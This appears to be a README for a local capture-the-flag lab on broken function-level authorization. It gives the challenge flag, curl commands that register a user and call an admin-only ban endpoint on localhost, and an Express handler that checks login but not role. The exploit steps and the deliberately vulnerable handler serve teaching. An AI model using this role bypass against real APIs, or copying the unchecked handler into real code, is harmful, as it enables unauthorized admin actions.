# Broken Function Level Authorization (BFLA) — Easy

**Category:** 07-api
**Flag:** `FLAG{bfla_easy_ok}`

## Objective

The "ban user" button is only ever shown to admins. The endpoint
behind it doesn't check that at all.

## Run

```bash
./run.sh   # port 15201
```

## Curl

```bash
curl -s -X POST http://localhost:15201/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:15201/login -H 'Content-Type: application/json' -d '{"username":"attacker"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s -X POST http://localhost:15201/api/admin/users/1/ban -H "Authorization: Bearer $TOKEN"
curl -s http://localhost:15201/api/admin/flag -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
app.post('/api/admin/users/:id/ban', auth, (req, res) => {   // 🚨 `auth` only checks you're logged in as SOMEONE
  target.banned = true;
});
```

Hiding a button in the UI is not access control. The server never
checks the caller's role at all — any authenticated account can call
an "admin-only" function directly.
